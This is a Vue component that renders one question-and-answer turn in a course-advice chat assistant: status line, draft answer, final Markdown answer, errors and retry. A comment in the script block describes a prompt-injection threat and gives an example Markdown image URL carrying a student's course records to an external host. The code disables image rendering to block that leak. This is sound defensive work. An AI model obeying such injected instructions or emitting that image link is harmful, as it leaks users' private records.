<template>
  <article class="turn" aria-label="一輪問答">
    <div class="turn-user">
      <p class="bubble-user">{{ input }}</p>
    </div>

    <div class="turn-assistant">
      <span class="turn-avatar" aria-hidden="true">
        <Icon icon="mingcute:school-line" class="h-5 w-5" />
      </span>
      <div class="turn-body">
        <!--
          等待狀態列。CPU-only 一題要數分鐘,只有 loading 動畫的話使用者無從判斷
          是還在跑還是當掉了,所以這裡同時給「在做什麼」與「跑了多久」。
          文字來自後端的 progress 事件(人話,不含工具名),太久沒有新事件時輪播等待語。
        -->
        <p class="turn-status">
          <template v-if="finished && errorMessage">
            <Icon icon="mingcute:warning-line" class="h-4 w-4 status-failed" aria-hidden="true" />
            <span :title="`發問時間 ${startedAtText}`">沒有完成 · 耗時 {{ elapsedText }}</span>
          </template>
          <template v-else-if="finished">
            <Icon icon="mingcute:check-circle-line" class="h-4 w-4 status-done" aria-hidden="true" />
            <span :title="`發問時間 ${startedAtText}`">耗時 {{ elapsedText }}</span>
          </template>
          <template v-else>
            <span class="loading loading-spinner loading-xs" aria-hidden="true"></span>
            <!-- 畫面上的句子會倒數、輪播;報讀器只念真的新進度 -->
            <span aria-hidden="true">{{ phase }}</span>
            <span class="sr-only" aria-live="polite">{{ lastThoughtText ?? phase }}</span>
            <span>· {{ elapsedText }}</span>
          </template>
        </p>

        <!-- 回答過程:連線、喚醒模型、思考、工具與結果、課程檢索每一關剩幾門(後端的 progress / search 事件) -->
        <ThinkingLog :lines="thoughts" :running="!finished" :answering="output.length > 0 || draft.length > 0" />

        <div class="answer-card" :class="{ 'is-error': outputError }">
          <div v-if="aborted" class="flex flex-wrap items-center gap-3">
            <p class="text-gray-600">已停止生成。</p>
            <button type="button" class="btn btn-sm btn-ghost" @click="emits('retry', input)">
              <Icon icon="mingcute:refresh-2-line" class="h-4 w-4" aria-hidden="true" />
              重新回答
            </button>
          </div>
          <!-- 還沒有字:用跟答案形狀一樣的骨架,比轉圈圈更不焦慮 -->
          <div v-else-if="output.length === 0 && !draft.length && !errorMessage && !finished" class="flex flex-col gap-2" aria-hidden="true">
            <span class="ui-skeleton h-4 w-11/12"></span>
            <span class="ui-skeleton h-4 w-9/12"></span>
            <span class="ui-skeleton h-4 w-7/12"></span>
          </div>
          <VueMarkdown v-else-if="output.length" :source="output" :plugins="markdownPlugins" class="answer-markdown" />
          <p v-else-if="!draft.length && !errorMessage && !candidates.length && !plans.length" class="text-gray-600">
            這一題沒有產生回答，可以換個問法再試一次。
          </p>
          <!--
            答案草稿(後端 answer_delta):還沒經過完整核對,淡色加標籤;最終答案到了整段取代它(answerDraft.ts)。
            停止或斷線時草稿留著讓人看到停在哪裡,但標成沒有核對完。
            放在 v-if 鏈外面,跟下面的 validation 說明同樣的理由(Chat.test.ts)。
          -->
          <div v-if="draft.length && !output.length" class="answer-draft" :aria-busy="!finished">
            <p class="answer-draft-label" role="status">
              <Icon icon="mingcute:loading-line" class="h-4 w-4" :class="{ 'animate-spin': !finished }" aria-hidden="true" />
              <span>{{ finished ? "沒有核對完，內容僅供參考" : "核對課程資料中，內容可能會更正" }}</span>
            </p>
            <VueMarkdown :source="draft" :plugins="draftMarkdownPlugins" class="answer-markdown" />
          </div>
          <!--
            後端核對課程資料後更正或換掉了答案(validation 事件):上面的文字已經是更正後的版本,這裡說一聲。
            必須放在上面那條 v-if / v-else-if 鏈的外面,插在中間會把「沒有產生回答」接到它後面(Chat.test.ts)。
          -->
          <p v-if="validationNote" class="ui-alert ui-alert-info mt-3" role="status">
            <Icon icon="mingcute:information-line" class="h-5 w-5" aria-hidden="true" />
            <span>{{ validationNote }}</span>
          </p>
          <CourseCandidates v-if="candidates.length" :courses="candidates" />
          <SchedulePlans v-if="plans.length" :plans="plans" />

          <!--
            錯誤:先用人話說發生什麼事、給「重試」;技術細節預設摺疊(回報問題時用得到,
            先前它被丟棄,畫面上只剩「系統發生錯誤」,連是哪個例外都不知道)。
          -->
          <div v-if="errorMessage" class="ui-alert ui-alert-danger mt-3" role="alert">
            <Icon icon="mingcute:warning-line" class="h-5 w-5" aria-hidden="true" />
            <div class="grow min-w-0 flex flex-col gap-2">
              <p>{{ errorMessage }}可以再試一次，或換個問法。</p>
              <div>
                <button type="button" class="btn btn-sm" @click="emits('retry', input)">
                  <Icon icon="mingcute:refresh-2-line" class="h-4 w-4" aria-hidden="true" />
                  重試這一題
                </button>
              </div>
              <p v-if="requestId" class="text-xs text-gray-600">
                錯誤編號 <code>{{ shortRequestId(requestId) }}</code>（回報問題時請附上）
                <button type="button" class="btn btn-ghost btn-xs" @click="copyRequestId">
                  {{ copied ? "已複製" : "複製" }}
                </button>
              </p>
              <details v-if="errorDetail">
                <summary class="cursor-pointer text-xs text-gray-600">回報問題用的詳細資訊</summary>
                <pre class="mt-1 text-xs whitespace-pre-wrap break-all text-gray-600">{{ errorDetail }}</pre>
              </details>
            </div>
          </div>
        </div>

        <Teleport to="#StopGeneration">
          <button v-if="canStop" type="button" class="btn" @click="close">
            <Icon icon="mingcute:stop-circle-line" class="h-5 w-5" aria-hidden="true" />
            停止生成
          </button>
        </Teleport>
      </div>
    </div>
  </article>
</template>

<script setup lang="ts">
import { Icon } from "@iconify/vue";
import VueMarkdown from "vue-markdown-render";
import type MarkdownIt from "markdown-it";
import CourseCandidates from "./CourseCandidates.vue";
import SchedulePlans from "./SchedulePlans.vue";
import ThinkingLog from "./ThinkingLog.vue";
import { ref } from "vue";
import { useChat } from "../composables/useChat";
import { DRAFT_DISABLED_RULES } from "../composables/answerDraft";
import { shortRequestId } from "../utils/requestId";

const props = defineProps<{
  input: string;
  sessionId: string;
}>();
const emits = defineEmits<{
  (e: "finish", message: ChatMessage): void;
  (e: "error"): void;
  (e: "retry", question: string): void;
}>();

// 回答裡的 Markdown 圖片一律不渲染。圖片會被瀏覽器自動載入,網址可以夾帶資料:
// 模型若被課綱或 Moodle 內容裡的指令誘導,寫出 ![](https://外部網址/?d=修課紀錄),
// 使用者什麼都不用點,資料就送出去了。回答本來就用不到圖片,關掉沒有代價。
// nginx 的 CSP(img-src)是第二道防線。
const markdownPlugins = [(md: MarkdownIt) => md.disable("image")];
// 草稿不渲染連結與圖片:還沒經過完整核對(後端閘門遇到連結也會停送,這是前端這一側)
const draftMarkdownPlugins = [(md: MarkdownIt) => md.disable(DRAFT_DISABLED_RULES, true)];

const {
  output,
  canStop,
  outputError,
  candidates,
  plans,
  errorMessage,
  errorDetail,
  requestId,
  validationNote,
  draft,
  aborted,
  finished,
  startedAtText,
  elapsedText,
  phase,
  thoughts,
  lastThoughtText,
  close,
} = useChat({
  input: props.input,
  sessionId: props.sessionId,
  onFinish: (message) => emits("finish", message),
  onError: () => emits("error"),
});

// 出錯時顯示的錯誤編號:按一下複製,回報問題時貼上;維運用它在 log 找同一個請求
const copied = ref(false);
async function copyRequestId() {
  if (!requestId.value) return;
  try {
    await navigator.clipboard.writeText(requestId.value);
    copied.value = true;
  } catch {
    copied.value = false; // 沒有剪貼簿權限時,畫面上的短編號仍可手抄
  }
}
</script>

<style scoped>
/* 兩個助理的對話外觀一致(同樣的功能用同樣的元件):這裡的樣式與 AssistantChat.vue 同一套 */
.turn {
  display: flex;
  flex-direction: column;
  gap: var(--space-4);
}
.turn-user {
  display: flex;
  justify-content: flex-end;
}
/* 使用者的話用淺藍泡泡、政大藍字,助理的回答用白色卡片:一眼分得出誰說的 */
.bubble-user {
  max-width: 85%;
  padding: var(--space-3) var(--space-4);
  border-radius: var(--radius-lg) var(--radius-lg) var(--radius-sm) var(--radius-lg);
  background-color: var(--color-primary-surface-strong);
  color: var(--color-primary-text);
  white-space: pre-wrap;
  overflow-wrap: anywhere;
}
.turn-assistant {
  display: flex;
  align-items: flex-start;
  gap: var(--space-3);
}
.turn-avatar {
  display: inline-flex;
  flex: none;
  align-items: center;
  justify-content: center;
  width: var(--space-8);
  height: var(--space-8);
  border-radius: var(--radius-full);
  background-color: var(--color-primary-surface);
  color: var(--color-primary-text);
}
.turn-body {
  display: flex;
  flex: 1 1 auto;
  flex-direction: column;
  gap: var(--space-2);
  min-width: 0;
}
.turn-status {
  display: flex;
  align-items: center;
  gap: var(--space-2);
  min-height: var(--space-8);
  color: var(--color-gray-600);
  font-size: var(--text-sm);
}
.status-failed {
  flex: none;
  color: var(--color-danger);
}
.status-done {
  color: var(--color-success);
}
.answer-draft {
  color: var(--color-gray-500, #6b7280);
}
.answer-draft-label {
  display: flex;
  align-items: center;
  gap: 0.375rem;
  margin-bottom: 0.5rem;
  font-size: 0.8125rem;
}
.answer-card {
  min-width: 0;
  padding: var(--space-4);
  border: 1px solid var(--color-gray-200);
  border-radius: var(--radius-sm) var(--radius-lg) var(--radius-lg) var(--radius-lg);
  background-color: var(--color-gray-0);
  box-shadow: var(--shadow-sm);
}
@media (min-width: 768px) {
  .answer-card {
    padding: var(--space-4) var(--space-6);
    font-size: var(--text-lg);
  }
  .bubble-user {
    font-size: var(--text-lg);
  }
}
</style>
